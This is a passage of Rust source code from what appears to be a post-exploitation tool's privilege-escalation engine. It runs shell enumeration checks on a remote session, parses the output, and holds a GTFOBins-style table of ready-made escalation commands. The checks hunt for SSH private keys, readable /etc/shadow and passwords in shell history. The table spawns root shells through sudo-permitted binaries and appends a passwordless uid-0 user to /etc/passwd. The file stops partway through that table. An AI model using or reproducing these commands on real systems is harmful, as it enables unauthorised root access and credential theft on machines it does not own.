//! Privilege-escalation engine: bounded enumeration checks over the control API, a pure
//! knowledge-based analysis of the collected facts, and Markdown report rendering.
//!
//! * [`enumerate`] runs POSIX-sh-safe checks on a session through `Run` and returns an
//!   [`EnumReport`] (raw check output + a parsed [`Summary`]).
//! * [`analyze`] is a pure function over an [`EnumReport`]: it ranks escalation candidates from an
//!   embedded GTFOBins/LOLBAS-style table and returns an [`Analysis`].
//! * [`render_report`] turns session metadata + report + analysis + transcript into Markdown.

use std::collections::BTreeMap;
use std::time::Instant;

use serde::{Deserialize, Serialize};

use crate::client::ControlClient;
use crate::protocol::SessionInfo;
use crate::util::{format_utc, now_unix};

// ---------------------------------------------------------------------------------------------
// Types
// ---------------------------------------------------------------------------------------------

/// Result of one enumeration check.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct CheckResult {
    /// Check id (`identity`, `system`, ...).
    pub id: String,
    /// Human title.
    pub title: String,
    /// `ok`, `timeout` (partial output) or `error`.
    pub status: String,
    /// Raw command output (bounded on the target).
    pub output: String,
    /// Wall-clock duration of the check.
    pub duration_ms: u64,
}

/// Parsed facts extracted from the raw check output.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Default)]
pub struct Summary {
    pub user: String,
    pub uid: String,
    pub groups: Vec<String>,
    pub hostname: String,
    pub os_name: String,
    pub kernel: String,
    pub sudo_rules: Vec<String>,
    pub suid_bins: Vec<String>,
    pub sgid_bins: Vec<String>,
    pub cap_bins: Vec<String>,
    pub cron_entries: Vec<String>,
    /// Writable interesting paths. Directory entries end with `/`.
    pub writable_files: Vec<String>,
    pub readable_shadow: bool,
    pub docker_group: bool,
    pub lxd_group: bool,
    pub disk_group: bool,
    pub pkexec: bool,
    pub sudo_version: String,
    pub path_env: String,
    pub ssh_keys: Vec<String>,
    pub history_hits: Vec<String>,
}

/// Full result of an enumeration run.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct EnumReport {
    pub session: String,
    pub os: String,
    pub generated_at: u64,
    pub checks: Vec<CheckResult>,
    pub summary: Summary,
}

/// One escalation candidate produced by [`analyze`].
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Candidate {
    /// Priority within its generation order (lower = checked first).
    pub rank: u32,
    /// Short vector id: `identity`, `sudo`, `suid`, `capabilities`, `groups`, `writable`,
    /// `cron`, `path`, `pkexec`, `kernel`, `credentials`, `history`.
    pub vector: String,
    pub title: String,
    pub evidence: String,
    pub command: String,
    pub why: String,
    /// `high`, `medium` or `low`.
    pub confidence: String,
    pub reference: String,
}

/// A kernel-version-based escalation hint (always cautious: version ranges only).
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KernelHint {
    pub name: String,
    pub cve: String,
    pub kernel: String,
    pub detail: String,
    pub confidence: String,
    pub reference: String,
}

/// Result of [`analyze`].
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Analysis {
    pub session: String,
    pub generated_at: u64,
    pub candidates: Vec<Candidate>,
    pub kernel_hints: Vec<KernelHint>,
    pub notes: Vec<String>,
}

// ---------------------------------------------------------------------------------------------
// Enumeration checks
// ---------------------------------------------------------------------------------------------

/// One built-in enumeration check.
#[derive(Debug, Clone, Copy)]
pub struct CheckDef {
    pub id: &'static str,
    pub title: &'static str,
    pub timeout_ms: u64,
    pub command: &'static str,
}

/// All checks in execution order. Commands are POSIX-sh safe, bounded with `head`/`tail`, and
/// quiet on stderr so they work on a plain `/bin/sh` without a TTY.
pub const CHECKS: &[CheckDef] = &[
    CheckDef {
        id: "identity",
        title: "Identity and groups",
        timeout_ms: 8_000,
        command: r#"echo "=== id ==="; id 2>/dev/null; echo "=== whoami ==="; whoami 2>/dev/null; echo "=== groups ==="; id -nG 2>/dev/null; echo "=== home ==="; echo "$HOME"; echo "=== shell ==="; echo "$SHELL"; echo "=== umask ==="; umask 2>/dev/null"#,
    },
    CheckDef {
        id: "system",
        title: "Operating system and kernel",
        timeout_ms: 10_000,
        command: r#"echo "=== uname ==="; uname -a 2>/dev/null; echo "=== kernel ==="; uname -r 2>/dev/null; echo "=== osrelease ==="; cat /etc/os-release 2>/dev/null | head -n 12; echo "=== issue ==="; head -n 3 /etc/issue 2>/dev/null; echo "=== container ==="; ls -la /.dockerenv /run/.containerenv 2>/dev/null | head -n 5; cat /proc/1/cgroup 2>/dev/null | head -n 5"#,
    },
    CheckDef {
        id: "sudo",
        title: "Sudo rules and version",
        timeout_ms: 12_000,
        command: r#"echo "=== sudo_version ==="; sudo -V 2>/dev/null | head -n 2; echo "=== sudo_list ==="; sudo -n -l 2>/dev/null | head -n 40; echo "=== sudo_list_err ==="; sudo -n -l 2>&1 | head -n 5; echo "=== sudoers_files ==="; ls -la /etc/sudoers /etc/sudoers.d 2>/dev/null | head -n 20; echo "=== sudoers_d ==="; cat /etc/sudoers.d/* 2>/dev/null | head -n 30"#,
    },
    CheckDef {
        id: "suid",
        title: "SUID and SGID binaries",
        timeout_ms: 20_000,
        // `/opt` and `/usr/local` are depth-limited (a Homebrew prefix can hold 100k+ files and
        // make an unbounded `find /opt` run for minutes); the system directories are not.
        command: r#"echo "=== suid ==="; find /usr /bin /sbin /home /root /tmp /var/tmp /snap /srv -xdev -perm -4000 -type f 2>/dev/null | head -n 140; find /opt /usr/local -maxdepth 7 -xdev -perm -4000 -type f 2>/dev/null | head -n 40; echo "=== sgid ==="; find /usr /bin /sbin /home /root /tmp /var/tmp /snap /srv -xdev -perm -2000 -type f 2>/dev/null | head -n 60; find /opt /usr/local -maxdepth 7 -xdev -perm -2000 -type f 2>/dev/null | head -n 20"#,
    },
    CheckDef {
        id: "capabilities",
        title: "File capabilities",
        timeout_ms: 15_000,
        command: r#"echo "=== getcap ==="; command -v getcap >/dev/null 2>&1 && getcap -r /usr/bin /usr/sbin /bin /sbin /usr/local/bin 2>/dev/null | head -n 80; echo "=== cap_self ==="; grep -i '^Cap' /proc/self/status 2>/dev/null | head -n 6"#,
    },
    CheckDef {
        id: "cron",
        title: "Cron jobs and timers",
        timeout_ms: 12_000,
        command: r#"echo "=== cron_listing ==="; ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly /var/spool/cron /var/spool/cron/crontabs 2>/dev/null | head -n 60; echo "=== cron_system ==="; cat /etc/crontab /etc/cron.d/* 2>/dev/null | grep -v '^[[:space:]]*#' | grep -v '^[[:space:]]*$' | head -n 40; echo "=== cron_user ==="; crontab -l 2>/dev/null | grep -v '^[[:space:]]*#' | grep -v '^[[:space:]]*$' | head -n 20; echo "=== cron_writable ==="; for f in /etc/crontab /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly /var/spool/cron /var/spool/cron/crontabs; do [ -e "$f" ] && [ -w "$f" ] && echo "WRITABLE $f"; done; echo "=== timers ==="; ls /etc/systemd/system 2>/dev/null | head -n 20"#,
    },
    CheckDef {
        id: "writable",
        title: "Writable files and directories",
        timeout_ms: 20_000,
        command: r#"echo "=== writable_etc ==="; for f in /etc/passwd /etc/shadow /etc/sudoers /etc/group /etc/hosts /etc/ld.so.preload /etc/ld.so.conf /etc/profile /etc/bash.bashrc /etc/environment /etc/sudoers.d /etc/ld.so.conf.d /etc/systemd/system /etc/init.d /etc/cron.d /etc/crontab /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly; do [ -e "$f" ] && [ -w "$f" ] && echo "WRITABLE $f"; done; echo "=== writable_dirs ==="; for d in /usr/local/bin /usr/local/sbin /usr/bin /bin /sbin /usr/sbin /opt /tmp /var/tmp /dev/shm /etc /etc/profile.d /etc/zsh; do [ -d "$d" ] && [ -w "$d" ] && echo "WRITABLE_DIR $d"; done; echo "=== writable_etc_files ==="; find /etc -maxdepth 3 -type f -writable 2>/dev/null | head -n 30; echo "=== shadow_readable ==="; [ -r /etc/shadow ] && echo YES || echo NO"#,
    },
    CheckDef {
        id: "environment",
        title: "Environment and PATH",
        timeout_ms: 8_000,
        command: r#"echo "=== env ==="; env 2>/dev/null | head -n 60; echo "=== path ==="; echo "$PATH"; echo "=== path_check ==="; oldIFS=$IFS; IFS=:; for d in $PATH; do [ -z "$d" ] && continue; [ "$d" = "." ] && echo "DOT_IN_PATH"; [ -d "$d" ] && [ -w "$d" ] && echo "WRITABLE_PATH $d"; done; IFS=$oldIFS"#,
    },
    CheckDef {
        id: "processes",
        title: "Running processes",
        timeout_ms: 10_000,
        command: r#"echo "=== ps ==="; ps auxww 2>/dev/null | head -n 60"#,
    },
    CheckDef {
        id: "network",
        title: "Network configuration",
        timeout_ms: 10_000,
        command: r#"echo "=== interfaces ==="; (ip addr 2>/dev/null || ifconfig 2>/dev/null) | head -n 40; echo "=== listening ==="; (ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null || netstat -an 2>/dev/null) | head -n 40; echo "=== routes ==="; (ip route 2>/dev/null || route -n 2>/dev/null) | head -n 15; echo "=== hosts ==="; cat /etc/hosts 2>/dev/null | head -n 15"#,
    },
    CheckDef {
        id: "home",
        title: "Home directory and SSH keys",
        timeout_ms: 12_000,
        command: r#"echo "=== home_listing ==="; ls -la "$HOME" 2>/dev/null | head -n 40; echo "=== ssh_dir ==="; ls -la "$HOME/.ssh" 2>/dev/null | head -n 30; echo "=== ssh_files ==="; find "$HOME/.ssh" -maxdepth 1 -type f 2>/dev/null | head -n 20; echo "=== home_writable ==="; for f in "$HOME/.bashrc" "$HOME/.profile" "$HOME/.bash_profile" "$HOME/.zshrc" "$HOME/.ssh/authorized_keys"; do [ -e "$f" ] && [ -w "$f" ] && echo "WRITABLE_HOME $f"; done; echo "=== other_homes ==="; ls -la /home /root /Users 2>/dev/null | head -n 30"#,
    },
    CheckDef {
        id: "history",
        title: "Shell history",
        timeout_ms: 10_000,
        command: r#"echo "=== history_files ==="; ls -la "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.sh_history" "$HOME/.history" "$HOME/.local/share/fish/fish_history" 2>/dev/null; echo "=== history_hits ==="; cat "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.sh_history" "$HOME/.history" 2>/dev/null | grep -Ei 'pass|sudo|ssh |token|secret|key|mysql|curl|wget|chmod|backup|\.bak|\.zip|tar ' | tail -n 40; echo "=== history_tail ==="; cat "$HOME/.bash_history" "$HOME/.zsh_history" 2>/dev/null | tail -n 30"#,
    },
    CheckDef {
        id: "pkexec",
        title: "pkexec / polkit",
        timeout_ms: 8_000,
        command: r#"echo "=== pkexec_bin ==="; command -v pkexec 2>/dev/null; ls -la /usr/bin/pkexec /bin/pkexec 2>/dev/null; echo "=== pkexec_version ==="; pkexec --version 2>/dev/null | head -n 3; echo "=== polkit_proc ==="; ps auxww 2>/dev/null | grep -i polkit | grep -v grep | head -n 5; echo "=== os_pretty ==="; cat /etc/os-release 2>/dev/null | grep -E '^(NAME|VERSION|VERSION_ID|PRETTY_NAME)=' | head -n 4"#,
    },
];

/// Ids of every built-in check, in execution order.
pub fn check_ids() -> Vec<&'static str> {
    CHECKS.iter().map(|c| c.id).collect()
}

/// Run the selected checks on `session` through `Run` and return the parsed report.
///
/// `checks = None` runs every check in [`CHECKS`]; `Some(list)` runs only the named checks (in
/// [`CHECKS`] order, case-insensitive, duplicates ignored). Unknown names are an error.
pub async fn enumerate(
    client: &ControlClient,
    session: &str,
    checks: Option<Vec<String>>,
) -> Result<EnumReport, String> {
    enumerate_watched(client, session, checks, None).await
}

/// Like [`enumerate`], optionally reporting progress: `on_step` is called before every check
/// (`check 2/13 · Sudo rules and version`) and before a timed-out check is retried, so a CLI can
/// show a live spinner/timer instead of appearing to hang.
pub async fn enumerate_watched(
    client: &ControlClient,
    session: &str,
    checks: Option<Vec<String>>,
    on_step: Option<&(dyn Fn(&str) + Send + Sync)>,
) -> Result<EnumReport, String> {
    let selected: Vec<&CheckDef> = match checks {
        None => CHECKS.iter().collect(),
        Some(names) => {
            let mut wanted: Vec<String> = Vec::new();
            for n in names {
                for part in n.split(',') {
                    let p = part.trim().to_ascii_lowercase();
                    if p.is_empty() {
                        continue;
                    }
                    if !CHECKS.iter().any(|c| c.id == p) {
                        return Err(format!(
                            "unknown check '{p}' (valid: {})",
                            check_ids().join(", ")
                        ));
                    }
                    if !wanted.contains(&p) {
                        wanted.push(p);
                    }
                }
            }
            if wanted.is_empty() {
                return Err(format!(
                    "no checks selected (valid: {})",
                    check_ids().join(", ")
                ));
            }
            CHECKS
                .iter()
                .filter(|c| wanted.iter().any(|w| w == c.id))
                .collect()
        }
    };

    // Session metadata is best-effort: it only tells us the OS hint for the report.
    let mut os = "unix".to_string();
    if let Ok(info) = client.get(session).await {
        if let Ok(si) = crate::client::session_from_get(&info) {
            if !si.os.is_empty() {
                os = si.os;
            }
        }
    }

    let mut results: Vec<CheckResult> = Vec::with_capacity(selected.len());
    for (idx, def) in selected.iter().enumerate() {
        if let Some(step) = on_step {
            step(&format!(
                "check {}/{} · {}",
                idx + 1,
                selected.len(),
                def.title
            ));
        }
        let started = Instant::now();
        match client.run(session, def.command, Some(def.timeout_ms)).await {
            Ok(run) => {
                let status = if run.timed_out { "timeout" } else { "ok" };
                results.push(CheckResult {
                    id: def.id.to_string(),
                    title: def.title.to_string(),
                    status: status.to_string(),
                    output: run.output,
                    duration_ms: started.elapsed().as_millis() as u64,
                });
            }
            Err(e) => {
                // A dead session fails every check; abort instead of waiting for each timeout.
                if idx == 0 {
                    return Err(e);
                }
                results.push(CheckResult {
                    id: def.id.to_string(),
                    title: def.title.to_string(),
                    status: "error".to_string(),
                    output: e,
                    duration_ms: started.elapsed().as_millis() as u64,
                });
            }
        }
    }

    // Checks that hit their timeout are retried once with a much larger budget. The first pass
    // on a cold or loaded target can be slow (e.g. the SUID `find` scan), and dropping its
    // findings left the summary without vectors on the first `conch root` run. The retry's Run
    // queues behind the still-running command on the target and its capture is delimited by
    // fresh sentinels, so late output from the first attempt cannot leak into it.
    let timed_out: Vec<String> = results
        .iter()
        .filter(|r| r.status == "timeout")
        .map(|r| r.id.clone())
        .collect();
    if !timed_out.is_empty() {
        if let Some(step) = on_step {
            step(&format!(
                "retrying timed-out check(s): {}",
                timed_out.join(", ")
            ));
        }
    }
    for result in results.iter_mut() {
        if result.status != "timeout" {
            continue;
        }
        let Some(def) = selected.iter().find(|d| d.id == result.id) else {
            continue;
        };
        let retry_timeout = def.timeout_ms.saturating_mul(3).min(60_000);
        let started = Instant::now();
        if let Ok(run) = client.run(session, def.command, Some(retry_timeout)).await {
            let retry_ms = started.elapsed().as_millis() as u64;
            result.duration_ms = result.duration_ms.saturating_add(retry_ms);
            // Keep whichever attempt captured more (a timed-out retry may still carry more of
            // the streamed output than the first attempt did).
            if run.output.len() > result.output.len() {
                result.output = run.output;
            }
            if !run.timed_out {
                result.status = "ok".to_string();
            }
        }
    }

    Ok(parse_report(session, &os, results))
}

// ---------------------------------------------------------------------------------------------
// Parsing: raw check output -> Summary
// ---------------------------------------------------------------------------------------------

/// Split `Run` output into `=== name ===` sections. Text before the first marker is ignored.
pub fn sections(output: &str) -> BTreeMap<String, String> {
    let mut map: BTreeMap<String, String> = BTreeMap::new();
    let mut current: Option<String> = None;
    for raw in output.lines() {
        let line = raw.trim_end_matches('\r');
        let t = line.trim();
        if t.starts_with("=== ") && t.ends_with(" ===") && t.len() > 8 {
            let name = t[4..t.len() - 4].trim().to_string();
            map.entry(name.clone()).or_default();
            current = Some(name);
            continue;
        }
        if let Some(name) = &current {
            let entry = map.entry(name.clone()).or_default();
            entry.push_str(line);
            entry.push('\n');
        }
    }
    map
}

fn section_lines(sections: &BTreeMap<String, String>, key: &str) -> Vec<String> {
    sections
        .get(key)
        .map(|s| {
            s.lines()
                .map(|l| l.trim().to_string())
                .filter(|l| !l.is_empty())
                .collect()
        })
        .unwrap_or_default()
}

fn first_line(sections: &BTreeMap<String, String>, key: &str) -> String {
    section_lines(sections, key)
        .into_iter()
        .next()
        .unwrap_or_default()
}

/// Build an [`EnumReport`] from raw check results (pure; used by [`enumerate`] and tests).
pub fn parse_report(session: &str, os: &str, checks: Vec<CheckResult>) -> EnumReport {
    let summary = build_summary(&checks);
    EnumReport {
        session: session.to_string(),
        os: os.to_string(),
        generated_at: now_unix(),
        checks,
        summary,
    }
}

/// Parse the [`Summary`] out of the check outputs.
pub fn build_summary(checks: &[CheckResult]) -> Summary {
    let mut sum = Summary::default();
    for chk in checks {
        if chk.status == "error" {
            continue;
        }
        let sec = sections(&chk.output);
        match chk.id.as_str() {
            "identity" => parse_identity(&sec, &mut sum),
            "system" => parse_system(&sec, &mut sum),
            "sudo" => parse_sudo(&sec, &mut sum),
            "suid" => parse_suid(&sec, &mut sum),
            "capabilities" => parse_caps(&sec, &mut sum),
            "cron" => parse_cron(&sec, &mut sum),
            "writable" => parse_writable(&sec, &mut sum),
            "environment" => parse_environment(&sec, &mut sum),
            "home" => parse_home(&sec, &mut sum),
            "history" => parse_history(&sec, &mut sum),
            "pkexec" => parse_pkexec(&sec, &mut sum),
            _ => {}
        }
    }
    // Derived group flags.
    let has = |g: &str| sum.groups.iter().any(|x| x == g);
    sum.docker_group = has("docker");
    sum.lxd_group = has("lxd");
    sum.disk_group = has("disk");
    sum
}

fn parse_identity(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let id_line = first_line(sec, "id");
    // uid=1000(bob) gid=1000(bob) groups=1000(bob),27(sudo)
    for tok in id_line.split_whitespace() {
        if let Some(rest) = tok.strip_prefix("uid=") {
            let digits: String = rest.chars().take_while(|c| c.is_ascii_digit()).collect();
            if !digits.is_empty() {
                sum.uid = digits;
            }
            if let (Some(a), Some(b)) = (rest.find('('), rest.find(')')) {
                if b > a + 1 {
                    sum.user = rest[a + 1..b].to_string();
                }
            }
        }
    }
    let who = first_line(sec, "whoami");
    if !who.is_empty() && !who.contains("not found") && !who.contains("uid=") {
        sum.user = who.split_whitespace().next().unwrap_or("").to_string();
    }
    let mut groups: Vec<String> = Vec::new();
    for g in first_line(sec, "groups").split_whitespace() {
        if !groups.iter().any(|x| x == g) {
            groups.push(g.to_string());
        }
    }
    if groups.is_empty() {
        // Fallback: groups=1000(bob),27(sudo) inside `id`
        if let Some(pos) = id_line.find("groups=") {
            for part in id_line[pos + 7..]
                .split_whitespace()
                .next()
                .unwrap_or("")
                .split(',')
            {
                if let (Some(a), Some(b)) = (part.find('('), part.find(')')) {
                    if b > a + 1 {
                        groups.push(part[a + 1..b].to_string());
                    }
                }
            }
        }
    }
    sum.groups = groups;
}

fn parse_system(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let uname_all = first_line(sec, "uname");
    let toks: Vec<&str> = uname_all.split_whitespace().collect();
    if toks.len() >= 2 {
        sum.hostname = toks[1].to_string();
    }
    let k = first_line(sec, "kernel");
    if !k.is_empty() {
        sum.kernel = k.split_whitespace().next().unwrap_or("").to_string();
    } else if toks.len() >= 3 {
        sum.kernel = toks[2].to_string();
    }

    // os-release: PRETTY_NAME="Ubuntu 22.04.3 LTS"
    let mut pretty = String::new();
    let mut name = String::new();
    let mut version = String::new();
    for line in section_lines(sec, "osrelease") {
        let (key, val) = match line.split_once('=') {
            Some(kv) => kv,
            None => continue,
        };
        let val = val.trim().trim_matches('"').trim_matches('\'').to_string();
        match key.trim() {
            "PRETTY_NAME" => pretty = val,
            "NAME" => name = val,
            "VERSION" => version = val,
            _ => {}
        }
    }
    if !pretty.is_empty() {
        sum.os_name = pretty;
    } else if !name.is_empty() {
        sum.os_name = if version.is_empty() {
            name
        } else {
            format!("{name} {version}")
        };
    } else if let Some(issue) = section_lines(sec, "issue").into_iter().next() {
        // /etc/issue often has \l / \n escapes; strip backslash escapes.
        let cleaned: String = issue
            .split_whitespace()
            .filter(|t| !t.starts_with('\\'))
            .collect::<Vec<_>>()
            .join(" ");
        if !cleaned.is_empty() {
            sum.os_name = cleaned;
        }
    }
    if sum.os_name.is_empty() && !toks.is_empty() {
        sum.os_name = toks[0].to_string();
    }
}

fn parse_sudo(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    for line in section_lines(sec, "sudo_version") {
        if let Some(rest) = line.strip_prefix("Sudo version") {
            let v = rest.split_whitespace().next().unwrap_or("").to_string();
            if !v.is_empty() {
                sum.sudo_version = v;
            }
            break;
        }
    }
    let mut rules: Vec<String> = Vec::new();
    for raw in sections_lines_raw(sec, "sudo_list") {
        let line = raw.trim();
        if line.is_empty() {
            continue;
        }
        if line.starts_with('(') {
            rules.push(collapse_ws(line));
        } else if let Some(last) = rules.last_mut() {
            // Wrapped continuation of the previous rule (sudo splits long lists across lines).
            let cont = line.starts_with('/') || line.starts_with(',');
            if cont {
                last.push(' ');
                last.push_str(&collapse_ws(line));
            }
        }
    }
    // NOPASSWD entries from /etc/sudoers.d (readable ones) are worth knowing too.
    for raw in sections_lines_raw(sec, "sudoers_d") {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with("Defaults") {
            continue;
        }
        if line.to_ascii_uppercase().contains("NOPASSWD") {
            // `bob ALL=(ALL) NOPASSWD: /bin/ls` -> `(ALL) NOPASSWD: /bin/ls` (sudo -l style).
            let rule = match line.find('(') {
                Some(idx) => collapse_ws(&line[idx..]),
                None => collapse_ws(line),
            };
            if !rules.iter().any(|r| r == &rule) {
                rules.push(rule);
            }
        }
    }
    rules.truncate(60);
    sum.sudo_rules = rules;
}

fn parse_suid(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let mut suid: Vec<String> = Vec::new();
    for key in ["suid", "suid_extra"] {
        for l in section_lines(sec, key) {
            if l.starts_with('/') && !suid.contains(&l) {
                suid.push(l);
            }
        }
    }
    suid.truncate(240);
    sum.suid_bins = suid;
    let mut sgid: Vec<String> = Vec::new();
    for l in section_lines(sec, "sgid") {
        if l.starts_with('/') && !sgid.contains(&l) {
            sgid.push(l);
        }
    }
    sgid.truncate(120);
    sum.sgid_bins = sgid;
}

fn parse_caps(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let mut caps: Vec<String> = Vec::new();
    for l in section_lines(sec, "getcap") {
        if l.starts_with('/') && l.contains("cap_") && !caps.contains(&l) {
            caps.push(l);
        }
    }
    caps.truncate(120);
    sum.cap_bins = caps;
}

fn parse_cron(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let mut entries: Vec<String> = Vec::new();
    for key in ["cron_system", "cron_user"] {
        for l in section_lines(sec, key) {
            if l.starts_with('#') {
                continue;
            }
            if !entries.contains(&l) {
                entries.push(l);
            }
        }
    }
    for l in section_lines(sec, "cron_writable") {
        if let Some(path) = l.strip_prefix("WRITABLE ") {
            let e = format!("writable: {}", path.trim());
            if !entries.contains(&e) {
                entries.push(e);
            }
        }
    }
    entries.truncate(80);
    sum.cron_entries = entries;
}

fn parse_writable(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let mut files: Vec<String> = Vec::new();
    let mut push = |p: String| {
        if !p.is_empty() && !files.contains(&p) {
            files.push(p);
        }
    };
    for l in section_lines(sec, "writable_etc") {
        if let Some(p) = l.strip_prefix("WRITABLE ") {
            push(p.trim().to_string());
        }
    }
    for l in section_lines(sec, "writable_dirs") {
        if let Some(p) = l.strip_prefix("WRITABLE_DIR ") {
            push(format!("{}/", p.trim().trim_end_matches('/')));
        }
    }
    for l in section_lines(sec, "writable_etc_files") {
        if l.starts_with('/') {
            push(l);
        }
    }
    files.truncate(200);
    sum.writable_files = files;
    sum.readable_shadow = section_lines(sec, "shadow_readable")
        .first()
        .map(|l| l.eq_ignore_ascii_case("yes"))
        .unwrap_or(false);
}

fn parse_environment(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    sum.path_env = first_line(sec, "path");
    // Writable PATH directories are also writable directories: record them for analysis.
    for l in section_lines(sec, "path_check") {
        if let Some(p) = l.strip_prefix("WRITABLE_PATH ") {
            let entry = format!("{}/", p.trim().trim_end_matches('/'));
            if !sum.writable_files.contains(&entry) {
                sum.writable_files.push(entry);
            }
        }
    }
}

fn parse_home(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let mut keys: Vec<String> = Vec::new();
    for l in section_lines(sec, "ssh_files") {
        if !l.starts_with('/') {
            continue;
        }
        let base = l.rsplit('/').next().unwrap_or("");
        // Private key candidates only: id_* (minus .pub), *.pem, *.key, or classic key names.
        let looks_like_key = !base.ends_with(".pub")
            && (base.starts_with("id_")
                || base.ends_with(".pem")
                || base.ends_with(".key")
                || base == "identity");
        if looks_like_key && !keys.contains(&l) {
            keys.push(l);
        }
    }
    keys.truncate(20);
    sum.ssh_keys = keys;
}

fn parse_history(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let mut hits: Vec<String> = Vec::new();
    for l in section_lines(sec, "history_hits") {
        if !hits.contains(&l) {
            hits.push(l);
        }
    }
    hits.truncate(30);
    sum.history_hits = hits;
}

fn parse_pkexec(sec: &BTreeMap<String, String>, sum: &mut Summary) {
    let bin = section_lines(sec, "pkexec_bin");
    sum.pkexec = bin.iter().any(|l| l.contains("pkexec"));
}

/// Raw (untrimmed, non-empty) lines of a section, keeping internal whitespace for parsing.
fn sections_lines_raw(sec: &BTreeMap<String, String>, key: &str) -> Vec<String> {
    sec.get(key)
        .map(|s| {
            s.lines()
                .map(|l| l.trim_end().to_string())
                .filter(|l| !l.trim().is_empty())
                .collect()
        })
        .unwrap_or_default()
}

/// Collapse runs of whitespace to single spaces.
fn collapse_ws(s: &str) -> String {
    s.split_whitespace().collect::<Vec<_>>().join(" ")
}

// ---------------------------------------------------------------------------------------------
// Embedded GTFOBins-style knowledge base
// ---------------------------------------------------------------------------------------------

/// One knowledge-base entry. `args` is appended after the binary (sudo: `sudo <path> <args>`;
/// SUID: `<path> <args>`). When `stdin` is non-empty the command is `<stdin> | sudo <path> <args>`.
struct KbEntry {
    bin: &'static str,
    /// GTFOBins page name (reference URL slug).
    page: &'static str,
    args: &'static str,
    why: &'static str,
    stdin: &'static str,
}

const fn kb(
    bin: &'static str,
    page: &'static str,
    args: &'static str,
    why: &'static str,
) -> KbEntry {
    KbEntry {
        bin,
        page,
        args,
        why,
        stdin: "",
    }
}

const fn kb_stdin(
    bin: &'static str,
    page: &'static str,
    stdin: &'static str,
    args: &'static str,
    why: &'static str,
) -> KbEntry {
    KbEntry {
        bin,
        page,
        args,
        why,
        stdin,
    }
}

/// Sudo escalations: `sudo <binary> <args>` spawns a shell or writes a root-owned file.
const SUDO_KB: &[KbEntry] = &[
    kb("vim", "vim", "-c ':!/bin/sh'", "vim's :! runs a command through a shell; under sudo that shell is root (add -es for a quieter start)"),
    kb("vi", "vi", "-c ':!/bin/sh'", "vi's :! runs a command through a shell as root"),
    kb("view", "vim", "-c ':!/bin/sh'", "view is vim in read-only mode; :! still runs a root shell"),
    kb("nano", "nano", "", "inside nano press Ctrl-R then Ctrl-X and run: reset; sh 1>&0 2>&0"),
    kb("pico", "nano", "", "pico is nano: Ctrl-R then Ctrl-X, then run: reset; sh 1>&0 2>&0"),
    kb("less", "less", "/etc/passwd", "less runs as root; type !/bin/sh at the pager prompt"),
    kb("more", "more", "/etc/passwd", "more runs as root; type !/bin/sh at the pager prompt"),
    kb("find", "find", r#". -exec /bin/sh \; -quit"#, "find -exec runs /bin/sh as root"),
    kb("bash", "bash", "", "sudo bash starts a root shell directly"),
    kb("sh", "sh", "", "sudo sh starts a root shell directly"),
    kb("dash", "dash", "", "sudo dash starts a root shell directly"),
    kb("zsh", "zsh", "", "sudo zsh starts a root shell directly"),
    kb("ksh", "ksh", "", "sudo ksh starts a root shell directly"),
    kb("python", "python", r#"-c 'import os; os.system("/bin/sh")'"#, "python -c runs a shell as root"),
    kb("python2", "python", r#"-c 'import os; os.system("/bin/sh")'"#, "python -c runs a shell as root"),
    kb("python3", "python", r#"-c 'import os; os.system("/bin/sh")'"#, "python3 -c runs a shell as root"),
    kb("perl", "perl", r#"-e 'exec "/bin/sh";'"#, "perl -e execs a root shell"),
    kb("ruby", "ruby", r#"-e 'exec "/bin/sh"'"#, "ruby -e execs a root shell"),
    kb("php", "php", r#"-r 'system("/bin/sh");'"#, "php -r runs a shell as root"),
    kb("node", "node", r#"-e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'"#, "node -e spawns a root shell"),
    kb("lua", "lua", r#"-e 'os.execute("/bin/sh")'"#, "lua -e runs a shell as root"),
    kb("awk", "awk", r#"'BEGIN {system("/bin/sh")}'"#, "awk's system() runs a shell as root"),
    kb("gawk", "gawk", r#"'BEGIN {system("/bin/sh")}'"#, "gawk's system() runs a shell as root"),
    kb("mawk", "mawk", r#"'BEGIN {system("/bin/sh")}'"#, "mawk's system() runs a shell as root"),
    kb("nawk", "nawk", r#"'BEGIN {system("/bin/sh")}'"#, "nawk's system() runs a shell as root"),
    kb("env", "env", "/bin/sh", "env executes the given program as root"),
    kb("tar", "tar", "-cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh", "tar's checkpoint-action runs a shell as root"),
    kb("zip", "zip", r#"/tmp/x.zip /etc/hosts -T -TT '/bin/sh #'"#, "zip's -TT test hook runs a shell as root"),
    kb("cp", "cp", "/etc/passwd /tmp/passwd.bak && echo 'pwn::0:0:root:/root:/bin/sh' >> /tmp/passwd.bak && sudo cp /tmp/passwd.bak /etc/passwd && su pwn", "copy /etc/passwd aside, append a passwordless uid-0 user, copy it back, then su pwn"),
    kb_stdin("tee", "tee", "echo 'pwn::0:0:root:/root:/bin/sh'", "-a /etc/passwd", "append a passwordless uid-0 user to /etc/passwd, then su pwn"),
    kb("nmap", "nmap", "--interactive", "older nmap: at the interactive prompt run !sh (removed in newer releases)"),
